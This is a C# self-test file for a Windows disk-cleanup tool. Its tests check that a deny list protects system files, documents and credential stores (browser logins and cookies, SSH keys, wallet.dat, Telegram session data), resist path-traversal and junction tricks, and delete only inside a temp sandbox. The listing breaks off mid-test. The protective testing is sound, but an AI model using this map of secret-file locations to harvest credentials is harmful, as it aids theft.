using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace DiskTriage
{
    public static class SelfTests
    {
        public static int RunAll()
        {
            string sandbox = Path.Combine(Path.GetTempPath(), "DiskTriage_TestSandbox");
            string junctionPath = Path.Combine(sandbox, "fake_cache\\evil_junction");
            int passed = 0;
            int failed = 0;

            Console.WriteLine("Песочница тестов: " + sandbox);

            try
            {
                CleanupSandboxSafe(sandbox, junctionPath);
                Directory.CreateDirectory(sandbox);

                RunTest("1. Red-Zone: система, секреты, криптокошельки, Windows\\Installer/Fonts, пути редакторов и автосейвы",
                    delegate { TestRedZone(sandbox); }, ref passed, ref failed);

                RunTest("2. Red-Zone: имя пользователя Music/Desktop НЕ даёт false-positive + Telegram user_data#2/#3",
                    delegate { TestRedZoneEdgeCases(); }, ref passed, ref failed);

                RunTest("3. Junction-ловушка (mklink /J — FastScanner + SafeDeleter не трогают цель)",
                    delegate { TestJunctionTrap(sandbox, junctionPath); }, ref passed, ref failed);

                RunTest("4. DryRun точно считает байты/файлы, не удаляет и не завышает DeletedDirs при пропусках",
                    delegate { TestDryRun(sandbox); }, ref passed, ref failed);

                RunTest("5. Clean защищает свежий Temp по LastWriteTimeUtc И CreationTimeUtc + автосейвы в Temp",
                    delegate { TestCleanAndFreshTempAndDesignerAutosaves(sandbox); }, ref passed, ref failed);

                RunTest("6. FastScanner respectRedZone=true (чистка) vs respectRedZone=false (InspectOnly) + TopFiles любого размера",
                    delegate { TestFastScannerRespectRedZone(sandbox); }, ref passed, ref failed);

                RunTest("7. EnsureLongPath с '/' + TryParseLocalizedSize с пробелами/NBSP + ReadOnly сохранность",
                    delegate { TestUtilitiesAndReadOnly(sandbox); }, ref passed, ref failed);

                RunTest("8. HtmlReportGenerator: UTF-8, сортировка ALERT перед OK, секция программ",
                    delegate { TestHtmlReport(sandbox); }, ref passed, ref failed);

                RunTest("9. Winapp2Parser: игнор RegKey/Default=True, блок Red-Zone, ExcludeKey, детекция",
                    delegate { TestWinapp2Parser(sandbox); }, ref passed, ref failed);

                RunTest("10. DuplicateFinder: 3-ступенчатый поиск + защита от удаления всех копий группы",
                    delegate { TestDuplicateFinder(sandbox); }, ref passed, ref failed);

                RunTest("11. ProgramUninstaller: MsiExec /I -> /X и разбор путей с пробелами",
                    delegate { TestProgramUninstaller(); }, ref passed, ref failed);

                RunTest("12. SecurityRemediation: hosts с бэкапом, безопасный Defender $env и белый список Run/RunOnce",
                    delegate { TestSecurityRemediation(sandbox); }, ref passed, ref failed);

                RunTest("13. TrustStore и бэкап/восстановление исключений Defender (trusted.ini, CanRemediate=false, парсинг снимка, Add-MpPreference $env)",
                    delegate { TestTrustStoreAndDefenderBackup(sandbox); }, ref passed, ref failed);

                RunTest("14. WritableDataDirectory: рабочая папка без остатка .tmp и переход на запасную при запрете записи",
                    delegate { TestWritableDataDirectory(sandbox); }, ref passed, ref failed);

                RunTest("15. CleanupProfilesAndSettings: settings.ini и профили очистки (Normal, Gaming, Developer, MediaDesign)",
                    delegate { TestCleanupProfilesAndSettings(sandbox); }, ref passed, ref failed);

                RunTest("16. CleanJournalAndRestorePoint: CSV-журнал с UTF-8 BOM, экранирование, HTML-отчёт и санитаризация Checkpoint-Computer",
                    delegate { TestCleanJournalAndRestorePoint(sandbox); }, ref passed, ref failed);

                RunTest("17. AppGameDetector: парсеры Steam/Epic, классификация Unity/Unreal/репак/портативная, фильтр мусора и дедупликация",
                    delegate { TestAppGameDetectorAndLaunchers(sandbox); }, ref passed, ref failed);

                RunTest("18. AppGameSafety: жёсткий блок системных/облачных/контейнерных путей, junction-защита и удаление в песочнице с CSV",
                    delegate { TestAppGameSafetyAndRemoval(sandbox); }, ref passed, ref failed);

                RunTest("19. AutoCacheHunter: Electron/Chromium кэши vs Local Storage/IndexedDB/Cookies, неподтверждённый Cache и дедупликация",
                    delegate { TestAutoCacheHunter(sandbox); }, ref passed, ref failed);

                RunTest("20. LeftoverHunter: белый список, индекс живых программ, порог свежести (<30/>90 дн) и детекция сохранений",
                    delegate { TestLeftoverHunter(sandbox); }, ref passed, ref failed);

                RunTest("21. DriverStoreCleaner + CompactOS: RU/EN парсер pnputil, выбор старых дублей, защита FIRMWARE и парсер CompactOS",
                    delegate { TestDriverStoreAndCompactOs(); }, ref passed, ref failed);

                RunTest("22. SecurityTriage v5 эвристики: Winlogon, IsSuspiciousCommandLine, критические службы/процессы, IFEO и BrowserPolicy",
                    delegate { TestSecurityTriageV5Heuristics(); }, ref passed, ref failed);

                RunTest("23. FileUnlocker: Restart Manager (собственный PID) и предохранители CanScheduleDeleteOnReboot без MoveFileExW",
                    delegate { TestFileUnlockerAndRebootGuard(sandbox); }, ref passed, ref failed);

                RunTest("24. QuarantineManager: полный цикл MZ -> DTQ1 + SHA-256 -> RestoreFile + отказ на System32\\notepad.exe",
                    delegate { TestQuarantineFullCycle(sandbox); }, ref passed, ref failed);

                RunTest("25. TrustStore v5 round-trip: 8 новых постоянных SecurityRemediationKind и запрет для TerminateProcess",
                    delegate { TestTrustStoreV5RoundTrip(sandbox); }, ref passed, ref failed);

                RunTest("26. MftFastScanner: ParseSyntheticMftRecord (USA fixup, $FILE_NAME, $DATA) + BuildTreemapFromFolderSizes",
                    delegate { TestMftFastScannerAndTreemap(); }, ref passed, ref failed);

                RunTest("27. DiskSnapshotDiff: сравнение 2 снимков в песочнице (+50 МБ рост, -30 МБ сжатие)",
                    delegate { TestDiskSnapshotDiff(sandbox); }, ref passed, ref failed);

                RunTest("28. ColdStorageAnalyzer: FindUnpackedArchivesInDirectory (>=80% vs одиночный) + ColdStorageAccumulator (>1г/>2г)",
                    delegate { TestColdStorageAnalyzer(sandbox); }, ref passed, ref failed);

                RunTest("29. WofFolderCompressor: EstimateCompression (сжимаемый vs случайный) + блок System32 и корня диска",
                    delegate { TestWofFolderCompressor(sandbox); }, ref passed, ref failed);

                RunTest("30. HardlinkDeduplicator: связывание 2 идентичных файлов (FileIndex, контент, CSV) + отказ на Red-Zone",
                    delegate { TestHardlinkDeduplicator(sandbox); }, ref passed, ref failed);

                RunTest("31. HiddenSpaceHunter: ParseFsutilUsnOutput (RU/EN), FindOrphanedProfilesInDir, BuildDiskpartCompactScript",
                    delegate { TestHiddenSpaceHunter(sandbox); }, ref passed, ref failed);

                RunTest("32. ProcessFreezer & AclResetter предохранители: отказ CanResetFileAcl и игнор PID<=4/собственного PID",
                    delegate { TestProcessFreezerAndAclResetterGuards(sandbox); }, ref passed, ref failed);

                RunTest("33. NetworkTelemetry & FileReputation: IsPrivateOrLoopbackIp, InspectFile (SHA-256/VT), CalculateShannonEntropy",
                    delegate { TestNetworkTelemetryAndFileReputation(sandbox); }, ref passed, ref failed);

                RunTest("34. SecurityTriage.DeepChecks: PS-профиль, доверенный DNS, ADS белый список и EnumerateAdsStreams в песочнице",
                    delegate { TestSecurityTriageDeepChecks(sandbox); }, ref passed, ref failed);

                RunTest("35. TrustStore v6 round-trip: все 9 новых SecurityRemediationKind v6 в trusted.ini",
                    delegate { TestTrustStoreV6RoundTrip(sandbox); }, ref passed, ref failed);
            }
            finally
            {
                CleanupSandboxSafe(sandbox, junctionPath);
            }

            Console.WriteLine(string.Format("\nИТОГ ТЕСТОВ: пройдено {0}, провалено {1}", passed, failed));
            return failed == 0 ? 0 : 1;
        }

        private static void RunTest(string name, Action action, ref int passed, ref int failed)
        {
            try
            {
                action();
                Console.WriteLine("[PASS] " + name);
                passed++;
            }
            catch (Exception ex)
            {
                Console.WriteLine("[FAIL] " + name + " -> " + ex.Message);
                failed++;
            }
        }

        private static void TestRedZone(string sandbox)
        {
            string[] mustBlock = new string[]
            {
                @"C:\Users\User\Desktop\report.docx",
                @"C:\Users\User\Documents\budget.xlsx",
                @"C:\Users\User\Яндекс.Диск\project.psd",
                @"C:\Users\User\Creative Cloud Files\brand.ai",
                @"D:\Documents\file.tmp",
                @"D:\OneDrive\photo.tmp",
                @"C:\Users\User",
                @"C:\Users\User\AppData",
                @"C:\Users\User\AppData\Local",
                @"C:\Users\User\AppData\Roaming",
                @"C:\Users\User\AppData\LocalLow",
                @"C:\Windows\System32\cmd.exe",
                @"C:\Windows\System32 \cmd.exe",
                @"\\.\C:\Windows\System32\cmd.exe",
                @"\??\C:\Windows\System32\cmd.exe",
                @"\\localhost\C$\Windows\System32\cmd.exe",
                @"C:\Windows\WinSxS\amd64_something",
                @"C:\Windows\Installer\1a2b3c.msi",
                @"C:\ProgramData\Package Cache\{guid}\pkg.exe",
                @"C:\Windows\servicing\Packages\a.mum",
                @"C:\Windows\Fonts\arial.ttf",
                @"C:\Users\User\AppData\Local\Microsoft\Windows\Fonts\Inter.ttf",
                @"C:\Windows\SoftwareDistribution\DataStore\DataStore.edb",
                @"C:\ProgramData\Microsoft\Search\Data\Applications\Windows\Windows.edb",
                @"C:\ProgramData\Microsoft\Crypto\RSA\key",
                @"C:\Users\User\AppData\Local\Google\Chrome\User Data\Default\Network\Cookies",
                @"C:\Users\User\AppData\Local\Google\Chrome\User Data\Default\Network\Cookies-journal",
                @"C:\Users\User\AppData\Local\Google\Chrome\User Data\Default\Login Data",
                @"C:\Users\User\AppData\Local\Google\Chrome\User Data\Default\Login Data-journal",
                @"C:\Users\User\AppData\Local\Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn\000003.log",
                @"C:\Users\User\AppData\Local\Google\Chrome\User Data\Default\Sync Extension Settings\abc\0001.ldb",
                @"C:\Users\User\AppData\Local\Google\Chrome\User Data\Default\Bookmarks",
                @"C:\Users\User\AppData\Local\Google\Chrome\User Data\Default\History-journal",
                @"C:\Users\User\AppData\Local\Google\Chrome\User Data\Default\Preferences",
                @"C:\Users\User\AppData\Local\Google\Chrome\User Data\Default\IndexedDB\db",
                @"C:\Users\User\NTUSER.DAT",
                @"C:\Users\User\AppData\Local\Microsoft\Windows\UsrClass.dat",
                @"C:\Users\User\.ssh\id_rsa",
                @"C:\Temp\id_ed25519",
                @"C:\Temp\cert.pem",
                @"C:\Temp\private.key",
                @"C:\Temp\vpn.ovpn",
                @"C:\Users\User\AppData\Roaming\Telegram Desktop\tdata",
                @"C:\Users\User\AppData\Roaming\Telegram Desktop\tdata\key_datas",
                @"C:\Users\User\AppData\Roaming\Telegram Desktop\tdata\maps",
                @"C:\Users\User\AppData\Roaming\Telegram Desktop\tdata\D877F783D5D3EF8C",
                @"C:\Users\User\AppData\Roaming\Telegram Desktop\tdata\template\key",
                @"C:\Users\User\AppData\Roaming\Telegram Desktop\tdata\temp_session\secret",
                @"C:\Users\User\AppData\Roaming\Mozilla\Firefox\Profiles\abc\logins.json",
                @"C:\Users\User\OneDrive\photo.jpg",
                @"C:\Users\User\AppData\Local\Temp\..\Desktop\hack.txt",
                @"C:\Temp\vault.kdbx",
                @"C:\Temp\wallet.dat",
                // Автосейвы, восстановление, пресеты графических/CAD-редакторов и облачные кэши
                @"C:\Users\User\AppData\Local\Adobe\InDesign\Version 19.0\ru_RU\Caches\InDesign Recovery\rec.tmp",
                @"C:\Users\User\AppData\Roaming\Adobe\Adobe Photoshop 2024\AutoRecover\doc.psb",
                @"C:\Users\User\AppData\Roaming\Adobe\Adobe Photoshop 2024\Adobe Photoshop 2024 Settings\Actions Palette.psp",
                @"C:\Users\User\AppData\Roaming\Adobe\CameraRaw\Settings\my.xmp",
                @"C:\Users\User\AppData\Roaming\Figma\DesktopProfile\v1\data",
                @"C:\Users\User\AppData\Roaming\Figma\Desktop\state.bin",
                @"C:\Users\User\AppData\Roaming\Blender Foundation\Blender\4.2\config\startup.blend",
                @"C:\Users\User\AppData\Local\Google\DriveFS\12345\content_cache\d1\file",
                @"C:\Users\User\AppData\Local\Yandex\YandexDisk2\cache.db",
                @"C:\Users\User\AppData\Local\Temp\quit.blend",
                @"C:\Users\User\AppData\Local\Temp\scene_autosave.blend",
                @"C:\Users\User\AppData\Local\Temp\plan.sv$",
                @"C:\Users\User\AppData\Local\Temp\plan.ac$",
                @"C:\Users\User\AppData\Local\Temp\AutoBackup_of_logo.cdr",
                @"C:\Users\User\AppData\Local\Temp\Backup_of_banner.tmp",
                @"C:\Users\User\AppData\Local\Temp\drawing.abk",
                @"C:\Users\User\AppData\Local\Temp\contract.docx",
                @"C:\Users\User\AppData\Local\Temp\invoice.pdf",
                @"C:\ProgramData\Blackmagic Design\DaVinci Resolve\Support\Resolve Disk Database\db.bin"
            };

            for (int i = 0; i < mustBlock.Length; i++)
            {
                string reason;
                if (!SafeDeleter.IsRedZonePath(mustBlock[i], out reason))
                {
                    throw new Exception("Red-Zone НЕ заблокировал путь: " + mustBlock[i]);
                }
            }

            string[] mustAllow = new string[]
            {
                @"C:\Users\User\AppData\Local\Google\Chrome\User Data\Default\Cache\Cache_Data\f_00001",
                @"C:\Users\User\AppData\Local\Google\Chrome\User Data\Default\Cache\maps\tile.png",
                @"C:\Users\User\AppData\Roaming\Telegram Desktop\tdata\user_data\cache\file.jpg",
                @"C:\Users\User\AppData\Roaming\Telegram Desktop\tdata\user_data\media_cache\clip.mp4",
                @"C:\Users\User\AppData\Roaming\Telegram Desktop\tdata\temp\x.tmp",
                @"C:\Users\User\AppData\Roaming\Telegram Desktop\tdata\temp_data\x.tmp",
                @"C:\Program Files (x86)\Steam\appcache\httpcache\item.bin",
                @"C:\Program Files (x86)\Steam\steamapps\shadercache\730\foz.bin",
                @"C:\Users\User\AppData\Local\Adobe\CameraRaw\Cache2\raw_cache.dat",
                @"C:\Users\User\AppData\Roaming\Figma\Cache\f_0001",
                @"C:\Windows\Logs\CBS\CbsPersist_2025.log",
                @"C:\Windows\Logs\DISM\dism_log.txt",
                Path.Combine(sandbox, "cache_ok\\file.tmp")
            };

            for (int i = 0; i < mustAllow.Length; i++)
            {
                string reason;
                if (SafeDeleter.IsRedZonePath(mustAllow[i], out reason))
                {
                    throw new Exception("Red-Zone ошибочно заблокировал безопасный путь: " + mustAllow[i] + " (" + reason + ")");
                }
            }

            // Практическая попытка удаления InDesign Recovery и Cookies внутри песочницы
            string fakeRecovery = Path.Combine(sandbox, "InDesign Recovery");
            Directory.CreateDirectory(fakeRecovery);
            string precious = Path.Combine(fakeRecovery, "doc_state.tmp");
            File.WriteAllText(precious, "designer-recovery-data");

            CleanupItem badItem = new CleanupItem();
            badItem.Id = "test_red";
            badItem.Name = "RedTest";
            badItem.Zone = RiskZone.Green;
            badItem.ActionType = CleanupActionType.DeleteDirectoryContents;
            CleanupTarget t = new CleanupTarget();
            t.Path = fakeRecovery;
            badItem.Targets.Add(t);
            badItem.AllowedRoots.Add(fakeRecovery);

            CleanSummary res = SafeDeleter.Execute("C:\\", new List<CleanupItem> { badItem }, false, CancellationToken.None, null, null, Path.Combine(sandbox, "t1_journal.csv"));
            if (!File.Exists(precious))
            {
                throw new Exception("Файл внутри тестового InDesign Recovery был удалён!");
            }
            if (res.TotalBlockedRedZone == 0)
            {
                throw new Exception("Счётчик TotalBlockedRedZone должен быть > 0");
            }
        }

        private static void TestRedZoneEdgeCases()
        {
            string reason;
            // Имя пользователя "Music" или "Desktop" не должно блокировать кэши внутри AppData!
            string userMusicTemp = @"C:\Users\Music\AppData\Local\Temp\old_cache.tmp";
            if (SafeDeleter.IsRedZonePath(userMusicTemp, out reason))
            {
                throw new Exception("False-positive на имени пользователя Music: " + reason);
            }
            string userDesktopChrome = @"C:\Users\Desktop\AppData\Local\Google\Chrome\User Data\Default\Cache\f_01";
            if (SafeDeleter.IsRedZonePath(userDesktopChrome, out reason))
            {
                throw new Exception("False-positive на имени пользователя Desktop: " + reason);
            }
            // Но реальная папка Music внутри профиля обязана блокироваться!
            if (!SafeDeleter.IsRedZonePath(@"C:\Users\Music\Music\track.mp3", out reason))
            {
                throw new Exception("Реальная папка C:\\Users\\Music\\Music не заблокирована!");
            }

            // Telegram мультиаккаунт user_data#2, user_data#3
            string[] tgAllow = new string[]
            {
                @"C:\Users\User\AppData\Roaming\Telegram Desktop\tdata\user_data#2\cache\img.jpg",
                @"C:\Users\User\AppData\Roaming\Telegram Desktop\tdata\user_data#3\media_cache\vid.mp4",
                @"C:\Users\User\AppData\Roaming\AyuGram Desktop\tdata\user_data#12\cache\a.bin"
            };
            for (int i = 0; i < tgAllow.Length; i++)
            {
                if (SafeDeleter.IsRedZonePath(tgAllow[i], out reason))
                {
                    throw new Exception("Red-Zone ошибочно заблокировал Telegram мультиаккаунт: " + tgAllow[i] + " (" + reason + ")");
                }
            }

            string[] tgBlock = new string[]
            {
                @"C:\Users\User\AppData\Roaming\Telegram Desktop\tdata\user_data#2",
                @"C:\Users\User\AppData\Roaming\Telegram Desktop\tdata\user_data#2\settings",
                @"C:\Users\User\AppData\Roaming\Telegram Desktop\tdata\user_data#abc\cache\x.tmp"
            };
            for (int i = 0; i < tgBlock.Length; i++)
            {
                if (!SafeDeleter.IsRedZonePath(tgBlock[i], out reason))
                {
                    throw new Exception("Red-Zone НЕ заблокировал опасный путь Telegram: " + tgBlock[i]);
                }
            }
        }

        private static void TestJunctionTrap(string sandbox, string junctionPath)
        {
            string secretDir = Path.Combine(sandbox, "secret_vault");
            string cacheDir = Path.Combine(sandbox, "fake_cache");
            Directory.CreateDirectory(secretDir);
            Directory.CreateDirectory(cacheDir);

            string secretFile = Path.Combine(secretDir, "secret_keys.tmp");
            File.WriteAllText(secretFile, "DO_NOT_DELETE_SECRET_CONTENT");

            string junkFile = Path.Combine(cacheDir, "normal_junk.tmp");
            File.WriteAllBytes(junkFile, new byte[2048]);

            string mklinkOut;
            int code = SystemInspectors.RunProcessCapture("cmd.exe", string.Format("/c mklink /J \"{0}\" \"{1}\"", junctionPath, secretDir), 10000, out mklinkOut);
            if (code != 0 || !NativeWin32.IsReparsePointPath(junctionPath))
            {
                throw new Exception("Не удалось создать тестовый Junction через mklink /J: " + mklinkOut);
            }

            // 1. Проверяем FastScanner
            long bytes;
            long files;
            long skippedRecent;
            long skippedRed;
            long skippedReparse;
            FastScanner.MeasureDirectorySafe(cacheDir, "*", true, 0, DateTime.MaxValue, true, null, 0, CancellationToken.None,
                out bytes, out files, out skippedRecent, out skippedRed, out skippedReparse);

            if (skippedReparse < 1)
            {
                throw new Exception("FastScanner не зафиксировал ReparsePoint!");
            }
            if (files != 1 || bytes != 2048)
            {
                throw new Exception(string.Format("FastScanner зашёл в Junction! Ожидался 1 файл (2048 Б), получено {0} ({1} Б)", files, bytes));
            }

            // 2. Проверяем SafeDeleter (боевой режим внутри песочницы)
            CleanupItem item = new CleanupItem();
            item.Id = "test_junction";
            item.Name = "JunctionCacheTest";
            item.Zone = RiskZone.Green;
            item.ActionType = CleanupActionType.DeleteDirectoryContents;
            CleanupTarget t = new CleanupTarget();
            t.Path = cacheDir;
            item.Targets.Add(t);
            item.AllowedRoots.Add(cacheDir);

            CleanSummary summary = SafeDeleter.Execute("C:\\", new List<CleanupItem> { item }, false, CancellationToken.None, null, null, Path.Combine(sandbox, "t3_journal.csv"));
            if (!File.Exists(secretFile))
            {
                throw new Exception("КРИТИЧЕСКИЙ ПРОВАЛ: секретный файл за Junction был удалён!");
            }
            if (File.ReadAllText(secretFile) != "DO_NOT_DELETE_SECRET_CONTENT")
            {
                throw new Exception("Содержимое секретного файла за Junction повреждено!");
            }
            if (File.Exists(junkFile))
            {
                throw new Exception("Обычный мусорный файл в кэше должен был удалиться.");
            }
            if (summary.TotalSkippedReparse < 1)
            {
                throw new Exception("SafeDeleter должен зафиксировать пропуск ReparsePoint.");
            }
        }

        private static void TestDryRun(string sandbox)
        {
            string dir = Path.Combine(sandbox, "dry_run_cache");
            Directory.CreateDirectory(dir);
            string f1 = Path.Combine(dir, "a.bin");
            string f2 = Path.Combine(dir, "b.bin");
            string subOld = Path.Combine(dir, "sub_old");
            string subKeep = Path.Combine(dir, "sub_keep");
            Directory.CreateDirectory(subOld);
            Directory.CreateDirectory(subKeep);
            string f3 = Path.Combine(subOld, "c.bin");
            string fFresh = Path.Combine(subKeep, "fresh.bin");

            File.WriteAllBytes(f1, new byte[4096]);
            File.WriteAllBytes(f2, new byte[6144]);
            File.WriteAllBytes(f3, new byte[5120]);
            File.WriteAllBytes(fFresh, new byte[1024]);

            DateTime oldTime = DateTime.UtcNow.AddHours(-72);
            File.SetCreationTimeUtc(f1, oldTime);
            File.SetLastWriteTimeUtc(f1, oldTime);
            File.SetCreationTimeUtc(f2, oldTime);
            File.SetLastWriteTimeUtc(f2, oldTime);
            File.SetCreationTimeUtc(f3, oldTime);
            File.SetLastWriteTimeUtc(f3, oldTime);
            Directory.SetCreationTimeUtc(subOld, oldTime);
            Directory.SetLastWriteTimeUtc(subOld, oldTime);
            Directory.SetCreationTimeUtc(subKeep, oldTime);
            Directory.SetLastWriteTimeUtc(subKeep, oldTime);

            long expectedBytes = 4096 + 6144 + 5120;

            CleanupItem item = new CleanupItem();
            item.Id = "test_dry";
            item.Name = "DryRunTest";
            item.Zone = RiskZone.Green;
            item.ActionType = CleanupActionType.DeleteDirectoryContents;
            item.MinAgeHours = 24;
            CleanupTarget t = new CleanupTarget();
            t.Path = dir;
            item.Targets.Add(t);
            item.AllowedRoots.Add(dir);

            CleanSummary summary = SafeDeleter.Execute("C:\\", new List<CleanupItem> { item }, true, CancellationToken.None, null);
            if (!summary.DryRun)
            {
                throw new Exception("Флаг DryRun в summary не установлен.");
            }
            if (summary.TotalFreedBytes != expectedBytes || summary.TotalDeletedFiles != 3)
            {
                throw new Exception(string.Format("Неверный подсчёт DryRun: ожидалось {0} Б / 3 файла, получено {1} Б / {2} файлов",
                    expectedBytes, summary.TotalFreedBytes, summary.TotalDeletedFiles));
            }
            // subOld полностью очистится (DeletedDirs=1), а subKeep содержит свежий файл — НЕ должен считаться удаляемой папкой!
            if (summary.TotalDeletedDirs != 1)
            {
                throw new Exception("DryRun неверно посчитал DeletedDirs для папки с пропущенным файлом: получено " + summary.TotalDeletedDirs);
            }
            if (!File.Exists(f1) || !File.Exists(f2) || !File.Exists(f3) || !File.Exists(fFresh))
            {
                throw new Exception("DryRun удалил файл(ы)!");
            }
        }

        private static void TestCleanAndFreshTempAndDesignerAutosaves(string sandbox)
        {
            string tempDir = Path.Combine(sandbox, "temp_age_test");
            Directory.CreateDirectory(tempDir);

            string oldFile = Path.Combine(tempDir, "old_cache.tmp");
            string freshWriteFile = Path.Combine(tempDir, "fresh_write.tmp");
            string freshCreatedOldMtime = Path.Combine(tempDir, "unpacked_installer_old_mtime.tmp");
            string blenderAutosave = Path.Combine(tempDir, "quit.blend");
            string autocadAutosave = Path.Combine(tempDir, "floorplan.sv$");
            string corelAutosave = Path.Combine(tempDir, "AutoBackup_of_logo.cdr");
            string freshEmptySub = Path.Combine(tempDir, "fresh_installer_dir");
            Directory.CreateDirectory(freshEmptySub);

            File.WriteAllBytes(oldFile, new byte[8192]);
            File.WriteAllBytes(freshWriteFile, new byte[3072]);
            File.WriteAllBytes(freshCreatedOldMtime, new byte[4096]);
            File.WriteAllBytes(blenderAutosave, new byte[5000]);
            File.WriteAllBytes(autocadAutosave, new byte[6000]);
            File.WriteAllBytes(corelAutosave, new byte[7000]);

            DateTime oldTime = DateTime.UtcNow.AddHours(-72);
            // Старый файл (старые и CreationTime, и LastWriteTime) — должен удалиться
            File.SetCreationTimeUtc(oldFile, oldTime);
            File.SetLastWriteTimeUtc(oldFile, oldTime);

            // Свежий по LastWriteTime — должен остаться
            File.SetLastWriteTimeUtc(freshWriteFile, DateTime.UtcNow.AddMinutes(-30));

            // КЕЙС РАСПАКОВКИ УСТАНОВЩИКА: LastWriteTime старый (3 года назад), но CreationTime — только что!
            File.SetLastWriteTimeUtc(freshCreatedOldMtime, DateTime.UtcNow.AddYears(-3));
            File.SetCreationTimeUtc(freshCreatedOldMtime, DateTime.UtcNow.AddMinutes(-5));

            // Автосейвы графических/CAD-редакторов старше 72ч в Temp — ВСЕ обязаны выжить благодаря Red-Zone!
            File.SetCreationTimeUtc(blenderAutosave, oldTime);
            File.SetLastWriteTimeUtc(blenderAutosave, oldTime);
            File.SetCreationTimeUtc(autocadAutosave, oldTime);
            File.SetLastWriteTimeUtc(autocadAutosave, oldTime);
            File.SetCreationTimeUtc(corelAutosave, oldTime);
            File.SetLastWriteTimeUtc(corelAutosave, oldTime);

            CleanupItem item = new CleanupItem();
            item.Id = "test_temp";
            item.Name = "TempAgeTest";
            item.Zone = RiskZone.Green;
            item.ActionType = CleanupActionType.DeleteDirectoryContents;
            item.MinAgeHours = 24;
            CleanupTarget t = new CleanupTarget();
            t.Path = tempDir;
            item.Targets.Add(t);
            item.AllowedRoots.Add(tempDir);

            CleanSummary summary = SafeDeleter.Execute("C:\\", new List<CleanupItem> { item }, false, CancellationToken.None, null, null, Path.Combine(sandbox, "t5_journal.csv"));
            if (File.Exists(oldFile))
            {
                throw new Exception("Старый Temp-файл (>24ч) не был удалён.");
            }
            if (!File.Exists(freshWriteFile))
            {
                throw new Exception("Свежий Temp-файл (<24ч по LastWriteTime) был удалён!");
            }
            if (!File.Exists(freshCreatedOldMtime))
            {
                throw new Exception("КРИТИЧНО: распакованный файл со свежим CreationTimeUtc и старым LastWriteTimeUtc был удалён!");
            }
            if (!File.Exists(blenderAutosave) || !File.Exists(autocadAutosave) || !File.Exists(corelAutosave))
            {
                throw new Exception("КРИТИЧНО: автосейв (Blender/AutoCAD/Corel) в Temp был удалён!");
            }
            if (!Directory.Exists(freshEmptySub))
            {
                throw new Exception("Свежая пустая подпапка (<24ч) в Temp была удалена!");
            }
            if (summary.TotalDeletedFiles != 1 || summary.TotalFreedBytes != 8192 || summary.TotalSkippedRecent < 2 || summary.TotalBlockedRedZone < 3)
            {
                throw new Exception(string.Format("Неверные счётчики Clean: deleted={0}, bytes={1}, recent={2}, redZone={3}",
                    summary.TotalDeletedFiles, summary.TotalFreedBytes, summary.TotalSkippedRecent, summary.TotalBlockedRedZone));
            }
        }

        private static void TestFastScannerRespectRedZone(string sandbox)
        {
            string dir = Path.Combine(sandbox, "scanner_redzone_sync");
            Directory.CreateDirectory(dir);
            string normalCache = Path.Combine(dir, "tile.bin");
            string psdFile = Path.Combine(dir, "banner.psd");
            File.WriteAllBytes(normalCache, new byte[2000]);
            File.WriteAllBytes(psdFile, new byte[50000]);

            // 1. Очищаемая категория (InspectOnly = false → respectRedZone = true): НЕ должна считать banner.psd!
            CleanupItem cleanItem = new CleanupItem();
            cleanItem.Id = "test_clean_sync";
            cleanItem.Name = "CleanSync";
            cleanItem.InspectOnly = false;
            CleanupTarget t1 = new CleanupTarget();
            t1.Path = dir;
            cleanItem.Targets.Add(t1);
            cleanItem.AllowedRoots.Add(dir);

            FastScanner.EstimateSingleItem(cleanItem, null, null, CancellationToken.None);
            if (cleanItem.EstimatedBytes != 2000 || cleanItem.EstimatedFiles != 1 || cleanItem.SkippedRedZoneFiles < 1)
            {
                throw new Exception(string.Format("FastScanner (respectRedZone=true) неверно оценил: bytes={0}, files={1}, red={2}",
                    cleanItem.EstimatedBytes, cleanItem.EstimatedFiles, cleanItem.SkippedRedZoneFiles));
            }
            if (cleanItem.TopFiles.Count != 1 || !cleanItem.TopFiles[0].Path.EndsWith("tile.bin", StringComparison.OrdinalIgnoreCase))
            {
                throw new Exception("TopFiles должен собирать файлы любого размера (<10 МБ) и исключать Red-Zone!");
            }

            // 2. Обзорная категория (InspectOnly = true → respectRedZone = false): ДОЛЖНА видеть оба файла (52000 Б)!
            CleanupItem inspectItem = new CleanupItem();
            inspectItem.Id = "test_inspect_sync";
            inspectItem.Name = "InspectSync";
            inspectItem.InspectOnly = true;
            CleanupTarget t2 = new CleanupTarget();
            t2.Path = dir;
            inspectItem.Targets.Add(t2);
            inspectItem.AllowedRoots.Add(dir);

            FastScanner.EstimateSingleItem(inspectItem, null, null, CancellationToken.None);
            if (inspectItem.EstimatedBytes != 52000 || inspectItem.EstimatedFiles != 2)
            {
                throw new Exception(string.Format("FastScanner (InspectOnly=true) обнулил обзорную категорию: bytes={0}, files={1}",
                    inspectItem.EstimatedBytes, inspectItem.EstimatedFiles));
            }
        }

        private static void TestUtilitiesAndReadOnly(string sandbox)
        {
            // EnsureLongPath с прямыми слэшами '/'
            string lp = FormatHelper.EnsureLongPath("C:/Users/User/AppData/Local/Temp");
            if (lp != "\\\\?\\C:\\Users\\User\\AppData\\Local\\Temp")
            {
                throw new Exception("EnsureLongPath не нормализовал '/' в '\\': " + lp);
            }

            // TryParseLocalizedSize с пробелами/NBSP разделителей тысяч
            long parsed;
            if (!SystemInspectors.TryParseLocalizedSize("Использовано: 1 024,5 МБ", out parsed) || parsed != (long)(1024.5 * 1024 * 1024))
            {
                throw new Exception("TryParseLocalizedSize не распарсил '1 024,5 МБ': " + parsed);
            }
            if (!SystemInspectors.TryParseLocalizedSize("Used: 1\u00A0250.5 MB", out parsed) || parsed != (long)(1250.5 * 1024 * 1024))
            {
                throw new Exception("TryParseLocalizedSize не распарсил NBSP '1\\u00A0250.5 MB': " + parsed);
            }

            // Проверяем ResolveAfterEffectsDiskCacheSubdir: НИКОГДА не возвращает родителя (Temp / Work), только <parent>\Adobe\After Effects
            string fakeWork = Path.Combine(sandbox, "ae_work_root");
            Directory.CreateDirectory(fakeWork);
            string fakeRootDrive = FormatHelper.NormalizeDriveRoot(fakeWork);
            // Пока подпапки Adobe\After Effects нет — обязано вернуть null (не родительский fakeWork!)
            if (CleanupCatalog.ResolveAfterEffectsDiskCacheSubdir(fakeWork, fakeRootDrive) != null)
            {
                throw new Exception("ResolveAfterEffectsDiskCacheSubdir вернул родительскую папку без подпапки Adobe\\After Effects!");
            }
            string aeChild = Path.Combine(fakeWork, "Adobe\\After Effects");
            Directory.CreateDirectory(aeChild);
